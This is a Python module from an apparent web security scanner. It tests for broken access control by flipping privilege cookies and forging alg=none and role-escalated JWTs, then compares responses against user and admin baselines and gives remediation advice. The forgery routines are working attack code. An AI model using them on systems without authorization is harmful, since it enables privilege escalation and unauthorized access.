"""
Privilege tampering via cookies and JWTs.

Idea: many apps carry the caller's privilege level in a place the *client* can
edit — a boolean/role cookie (``admin=false``, ``role=user``, ``isAdmin=0``) or
a JWT whose signature is never really checked. If the server trusts that value
without a server-side authorization check, a low-priv user can simply rewrite it
and walk into privileged functionality. We test this the differential way:

  1. As USER, fetch a privileged/admin endpoint with the *real* session
     (baseline). If that already succeeds the endpoint isn't protected — skip.
  2. Re-send the SAME request with a tampered credential:
       (A) flip a privilege-hinting cookie value (false->true, user->admin,
           0->1/2), keeping every other cookie intact;
       (B) if a cookie/header value is a JWT, decode header+payload, mount the
           classic ``alg=none`` signature-strip and/or flip role/admin claims in
           the payload, then re-encode with an empty signature.
  3. Decide with the differential engine: if the tampered request now reaches
     privileged content — matching an ADMIN ground-truth baseline (MISSING_AC)
     or a success marker — while the untampered baseline was denied, access
     control is being enforced client-side only.

All base64url decode/encode is done manually with stdlib ``base64``. We NEVER
brute-force a signature; we only strip/replace it (alg=none) or re-sign empty.
The exact tampered cookie/token is recorded in ``extra`` and a copy-paste PoC in
``extra['poc']``.
"""
from __future__ import annotations

import base64
import json
from typing import Iterable, Optional
from urllib.parse import urlsplit, urlunsplit

from ..core.base import ScanContext, Technique
from ..core.differential import Verdict, _looks_denied
from ..core.models import (
    Confidence,
    Endpoint,
    Finding,
    HttpExchange,
    Role,
    Severity,
)

# Cookie NAMES that usually carry a privilege decision.
_PRIV_NAME_HINTS = (
    "admin", "role", "isadmin", "is_admin", "user_type", "usertype",
    "level", "priv", "privilege", "group", "access", "is_staff",
    "superuser", "staff", "perm", "acl",
)

# Cookie VALUE flips: low-priv token -> escalated token.
_VALUE_FLIPS = {
    "false": "true", "0": "1", "no": "yes", "off": "on", "n": "y",
    "user": "admin", "guest": "admin", "member": "admin", "standard": "admin",
    "normal": "admin", "basic": "admin", "regular": "admin",
}

# Payload claim keys we rewrite when escalating a JWT.
_ROLE_CLAIMS = ("role", "roles", "user_type", "usertype", "group",
                "level", "access", "scope", "grp", "typ_user")
_BOOL_CLAIMS = ("admin", "isadmin", "is_admin", "is_staff", "staff",
                "superuser", "root", "is_superuser")

# Path fragments that mark an endpoint as privileged / admin-only.
_ADMIN_PATH_HINTS = (
    "admin", "administrator", "manage", "management", "dashboard", "console",
    "internal", "backend", "staff", "moderator", "superuser", "config",
    "settings", "users", "delete", "system",
)

_MAX_PRIV_ENDPOINTS = 8

_REMEDIATION = (
    "Never derive authorization from a client-supplied cookie or an unverified "
    "token. Store the privilege decision server-side (session store) and check "
    "it on every request. For JWTs: reject the 'none' algorithm, pin the "
    "expected algorithm, and verify the signature with a server-held key before "
    "trusting any claim; treat role/admin claims as advisory only."
)


class CookieJwtTamperTechnique(Technique):
    """Detect privilege escalation via tampered privilege cookies / JWTs."""

    name = "cookie-jwt-tamper"
    read_only = True   # re-reads pages with a tampered privilege cookie/JWT
    description = (
        "Privilege tampering: flip role/boolean cookies and forge alg=none / "
        "role-escalated JWTs, then check whether a low-priv user reaches "
        "privileged content."
    )
    category = "access-control"

    def run(self, ctx: ScanContext) -> Iterable[Finding]:
        user_client = ctx.sessions.client_for(Role.USER)
        if user_client is None:
            return  # no low-priv identity to tamper from

        admin_client = (
            ctx.sessions.client_for(Role.ADMIN)
            if ctx.sessions.is_authenticated(Role.ADMIN)
            else None
        )

        priv_eps = _privileged_endpoints(ctx, admin_client is not None)
        if not priv_eps:
            return  # nothing worth escalating into

        cookies = dict(user_client.cookies)          # snapshot of USER's jar
        bearer = _authorization_of(user_client)

        # Per-endpoint caches so we fetch each baseline / admin ground-truth once.
        baselines: dict[int, Optional[HttpExchange]] = {}
        admin_exs: dict[int, Optional[HttpExchange]] = {}

        def baseline_for(i: int, ep: Endpoint) -> Optional[HttpExchange]:
            if i not in baselines:
                baselines[i] = _send(user_client, ep, role=Role.USER.value)
            return baselines[i]

        def admin_for(i: int, ep: Endpoint) -> Optional[HttpExchange]:
            if i not in admin_exs:
                admin_exs[i] = (
                    _send(admin_client, ep, role=Role.ADMIN.value)
                    if admin_client is not None else None
                )
            return admin_exs[i]

        seen: set[str] = set()

        # ---- (A) boolean / role cookies ---------------------------------
        for cname, cval in cookies.items():
            if not cval or _decode_jwt(cval)[0] is not None:
                continue  # empty, or a JWT (handled in section B)
            for new_val in _cookie_variants(cname, cval):
                fired = False
                for i, ep in enumerate(priv_eps):
                    tampered_cookies = dict(cookies)
                    tampered_cookies[cname] = new_val
                    tampered = _send(
                        user_client, ep,
                        cookies=tampered_cookies, role=Role.USER.value,
                    )
                    verdict = self._evaluate(
                        ctx, tampered, baseline_for(i, ep), admin_for(i, ep),
                    )
                    if verdict is None:
                        continue
                    key = f"cookie|{cname}|{ep.key()}"
                    if key in seen:
                        continue
                    seen.add(key)
                    fired = True
                    yield self._cookie_finding(
                        ep, cname, cval, new_val, tampered,
                        baseline_for(i, ep), verdict,
                    )
                    break  # one solid finding per cookie value is enough
                if fired:
                    break  # move on to the next cookie

        # ---- (B) JWT: alg=none / claim flipping -------------------------
        jwt_sources: list[tuple[str, str, str]] = []
        for cname, cval in cookies.items():
            if cval and _decode_jwt(cval)[0] is not None:
                jwt_sources.append(("cookie", cname, cval))
        if bearer:
            raw = _strip_bearer(bearer)
            if _decode_jwt(raw)[0] is not None:
                jwt_sources.append(("header", "Authorization", raw))

        for source, sname, token in jwt_sources:
            for attack, tampered_token in _jwt_variants(token):
                fired = False
                for i, ep in enumerate(priv_eps):
                    if source == "cookie":
                        tampered_cookies = dict(cookies)
                        tampered_cookies[sname] = tampered_token
                        tampered = _send(
                            user_client, ep,
                            cookies=tampered_cookies, role=Role.USER.value,
                        )
                    else:
                        tampered = _send(
                            user_client, ep,
                            headers={"Authorization": f"Bearer {tampered_token}"},
                            role=Role.USER.value,
                        )
                    verdict = self._evaluate(
                        ctx, tampered, baseline_for(i, ep), admin_for(i, ep),
                    )
                    if verdict is None:
                        continue
                    key = f"jwt|{source}|{sname}|{ep.key()}"
                    if key in seen:
                        continue
                    seen.add(key)
                    fired = True
                    yield self._jwt_finding(
                        ep, source, sname, token, attack, tampered_token,
                        tampered, baseline_for(i, ep), verdict,
                    )
                    break  # one finding per JWT source is enough
                if fired:
                    break  # this token already proven — stop trying variants

    # ------------------------------------------------------------------
    def _evaluate(
        self,
        ctx: ScanContext,
        tampered: Optional[HttpExchange],
        baseline: Optional[HttpExchange],
        admin_ex: Optional[HttpExchange],
    ) -> Optional[tuple]:
        """Decide whether a tampered request escalated privilege.

        Returns ``(confidence, diff, markers_hit)`` on a finding, else None.
        A finding requires: the tampered request reached content (not denied),
        the untampered baseline was denied (so tampering is what unlocked it),
        and — when an ADMIN baseline exists — the tampered body matches that
        privileged content (MISSING_AC) or a success marker fires.
        """
        if tampered is None or tampered.error or tampered.status == 0:
            return None
        if _looks_denied(tampered):
            return None  # tampering didn't grant access — AC holds
        baseline_denied = baseline is None or _looks_denied(baseline)
        if not baseline_denied:
            return None  # USER already had access; the tamper proves nothing

        diff = None
        if admin_ex is not None and not admin_ex.error and admin_ex.status:
            diff = ctx.diff(admin_ex, tampered)

        markers_hit = [
            m for m in ctx.success_markers
            if m and m.lower() in (tampered.body or "").lower()
        ]

        if markers_hit:
            conf = Confidence.CERTAIN
        elif diff is not None and diff.verdict == Verdict.MISSING_AC:
            conf = max(diff.confidence, Confidence.FIRM)
        elif diff is not None:
            # We have an admin ground truth but the tampered body doesn't match
            # privileged content — weak; a human should confirm.
            conf = Confidence.TENTATIVE
        else:
            # No admin ground truth: rely on the deny->allow state transition.
            conf = Confidence.FIRM
        return conf, diff, markers_hit

    # ------------------------------------------------------------------
    def _cookie_finding(
        self,
        ep: Endpoint,
        cname: str,
        orig: str,
        new_val: str,
        tampered: HttpExchange,
        baseline: Optional[HttpExchange],
        verdict: tuple,
    ) -> Finding:
        conf, diff, markers_hit = verdict
        base_status = baseline.status if baseline is not None else "n/a"
        reason = self._reason(diff, markers_hit)
        detail = (
            f"USER's baseline request to {ep.method} {ep.url} was denied "
            f"(status={base_status}), but re-sending it with the privilege "
            f"cookie tampered — '{cname}={new_val}' instead of '{cname}={orig}', "
            f"every other cookie left intact — returned privileged content: "
            f"status={tampered.status}, {tampered.length} bytes, no deny "
            f"markers. {reason} Authorization is being enforced on a "
            f"client-editable cookie."
        )
        return Finding(
            title=f"Privilege escalation via cookie '{cname}' on "
                  f"{urlsplit(ep.url).path}",
            technique=self.name,
            severity=Severity.CRITICAL if conf == Confidence.CERTAIN else Severity.HIGH,
            confidence=conf,
            url=tampered.url,
            detail=detail,
            remediation=_REMEDIATION,
            evidence=[e for e in (baseline, tampered) if e is not None],
            extra={
                "vector": "cookie",
                "cookie_name": cname,
                "original_value": orig,
                "tampered_value": new_val,
                "tampered_cookie": f"{cname}={new_val}",
                "verdict": diff.verdict.value if diff is not None else "deny_to_allow",
                "similarity": round(diff.similarity, 3) if diff is not None else None,
                "success_markers_hit": markers_hit,
                "poc": tampered.as_curl(),
            },
        )

    # ------------------------------------------------------------------
    def _jwt_finding(
        self,
        ep: Endpoint,
        source: str,
        sname: str,
        token: str,
        attack: str,
        tampered_token: str,
        tampered: HttpExchange,
        baseline: Optional[HttpExchange],
        verdict: tuple,
    ) -> Finding:
        conf, diff, markers_hit = verdict
        base_status = baseline.status if baseline is not None else "n/a"
        reason = self._reason(diff, markers_hit)
        where = "Authorization bearer header" if source == "header" else f"cookie '{sname}'"
        detail = (
            f"The {where} carries a JWT. USER's baseline request to "
            f"{ep.method} {ep.url} was denied (status={base_status}); re-sending "
            f"it with a forged token ({attack}) returned privileged content: "
            f"status={tampered.status}, {tampered.length} bytes, no deny "
            f"markers. {reason} The signature is not being verified server-side "
            f"(or the 'none' algorithm is accepted), so any claim in the token "
            f"can be rewritten by the client."
        )
        return Finding(
            title=f"JWT tampering ({attack}) grants privileged access on "
                  f"{urlsplit(ep.url).path}",
            technique=self.name,
            severity=Severity.CRITICAL if conf == Confidence.CERTAIN else Severity.HIGH,
            confidence=conf,
            url=tampered.url,
            detail=detail,
            remediation=_REMEDIATION,
            evidence=[e for e in (baseline, tampered) if e is not None],
            extra={
                "vector": "jwt",
                "source": source,
                "source_name": sname,
                "attack": attack,
                "original_token": token,
                "tampered_token": tampered_token,
                "verdict": diff.verdict.value if diff is not None else "deny_to_allow",
                "similarity": round(diff.similarity, 3) if diff is not None else None,
                "success_markers_hit": markers_hit,
                "poc": tampered.as_curl(),
            },
        )

    @staticmethod
    def _reason(diff, markers_hit: list) -> str:
        if markers_hit:
            return f"Response contains privileged success marker(s): {markers_hit}."
        if diff is not None:
            return f"Differential vs the ADMIN baseline: {diff.reason}."
        return "No ADMIN baseline was configured to confirm the content."


# ----------------------------------------------------------------------
# Module-level helpers
# ----------------------------------------------------------------------
def _privileged_endpoints(ctx: ScanContext, have_admin: bool) -> list[Endpoint]:
    """Endpoints worth escalating into: admin-hinted paths / admin-discovered.

    Falls back to a bounded slice of all endpoints ONLY when an ADMIN baseline
    exists to act as ground truth (otherwise we'd have no oracle at all)."""
    hinted: list[Endpoint] = []
    for ep in ctx.endpoints:
        path = urlsplit(ep.url).path.lower()
        if (ep.discovered_by == Role.ADMIN.value
                or any(h in path for h in _ADMIN_PATH_HINTS)):
            hinted.append(ep)
    if hinted:
        return hinted[:_MAX_PRIV_ENDPOINTS]
    if have_admin:
        return list(ctx.endpoints)[:_MAX_PRIV_ENDPOINTS]
    return []


def _cookie_variants(name: str, value: str) -> list[str]:
    """Escalated candidates for a privilege-hinting cookie. Empty if the cookie
    doesn't look like a privilege flag (avoids tampering unrelated cookies)."""
    v = (value or "").strip()
    vl = v.lower()
    nl = (name or "").lower()
    name_priv = any(h in nl for h in _PRIV_NAME_HINTS)
    value_priv = vl in _VALUE_FLIPS or v.isdigit()
    if not (name_priv or value_priv):
        return []

    out: list[str] = []

    def _add(cand: str) -> None:
        if cand and cand.lower() != vl and cand not in out:
            out.append(cand)

    if vl in _VALUE_FLIPS:
        _add(_VALUE_FLIPS[vl])
    if v.isdigit():
        _add("1")
        _add("2")
    if name_priv:
        for cand in ("true", "admin", "1"):
            _add(cand)
    return out


def _decode_jwt(token: str) -> tuple:
    """Return (header, payload) dicts for a compact JWS, else (None, None).

    A value counts as a JWT only if it is three base64url parts whose first two
    decode to JSON objects and the header carries an 'alg' key."""
    if not token or token.count(".") != 2:
        return None, None
    parts = token.split(".")
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
    except Exception:
        return None, None
    if not isinstance(header, dict) or not isinstance(payload, dict):
        return None, None
    if not any(k.lower() == "alg" for k in header):
        return None, None
    return header, payload


def _jwt_variants(token: str) -> list[tuple[str, str]]:
    """Forge tampered tokens: alg=none signature-strip, and role/admin-flipped
    payloads re-encoded with an empty signature. Never brute-forces a key."""
    header, payload = _decode_jwt(token)
    if header is None:
        return []

    flipped, changed = _flip_claims(payload)

    out: list[tuple[str, str]] = []
    # alg=none with the ORIGINAL claims — proves the signature isn't checked.
    out.append(("alg=none, signature stripped", _encode_jwt(header, payload, "none")))
    if changed:
        # alg=none with escalated claims — proves both.
        out.append(("alg=none, role/admin claims escalated",
                    _encode_jwt(header, flipped, "none")))
        # Capitalisation bypass for naive 'none' string checks.
        out.append(("alg=None, role/admin claims escalated",
                    _encode_jwt(header, flipped, "None")))
    return out


def _flip_claims(payload: dict) -> tuple[dict, bool]:
    """Rewrite existing role/admin claims to their privileged form."""
    p = dict(payload)
    changed = False
    for k in list(p.keys()):
        kl = k.lower()
        val = p[k]
        if kl in _ROLE_CLAIMS:
            if isinstance(val, list):
                p[k] = ["admin"]
            else:
                p[k] = "admin"
            changed = True
        elif kl in _BOOL_CLAIMS:
            p[k] = True
            changed = True
    return p, changed


def _encode_jwt(header: dict, payload: dict, alg: str) -> str:
    """Re-encode header+payload with `alg` and an EMPTY signature (alg=none)."""
    h = dict(header)
    h["alg"] = alg
    seg_h = _b64url_encode(json.dumps(h, separators=(",", ":")).encode("utf-8"))
    seg_p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    return f"{seg_h}.{seg_p}."          # trailing dot = empty signature


def _b64url_decode(seg: str) -> bytes:
    """base64url-decode a JWT segment, restoring stripped padding. Manual."""
    s = seg + "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(s.encode("ascii"))


def _b64url_encode(raw: bytes) -> str:
    """base64url-encode with padding stripped (JWT style). Manual."""
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def _authorization_of(client) -> Optional[str]:
    """Pull a persisted Authorization header off the client's session, if any."""
    try:
        return client.session.headers.get("Authorization")
    except Exception:
        return None


def _strip_bearer(value: str) -> str:
    parts = value.split(None, 1)
    if len(parts) == 2 and parts[0].lower() == "bearer":
        return parts[1].strip()
    return value.strip()


def _send(
    client,
    ep: Endpoint,
    *,
    cookies: Optional[dict] = None,
    headers: Optional[dict] = None,
    role: Optional[str] = None,
) -> Optional[HttpExchange]:
    """Re-issue an endpoint, optionally overriding cookies/headers. Never raises."""
    if client is None:
        return None
    method = (ep.method or "GET").upper()
    params = dict(ep.params)
    sp = urlsplit(ep.url)
    base = urlunsplit((sp.scheme, sp.netloc, sp.path, "", ""))
    try:
        if method == "GET":
            return client.request("GET", base, params=params,
                                  cookies=cookies, headers=headers, role=role)
        if ep.content_type and "json" in ep.content_type.lower():
            return client.request(method, base, json_body=params,
                                  cookies=cookies, headers=headers, role=role)
        return client.request(method, base, data=params,
                              cookies=cookies, headers=headers, role=role)
    except Exception:
        return None  # best-effort: swallow and move on
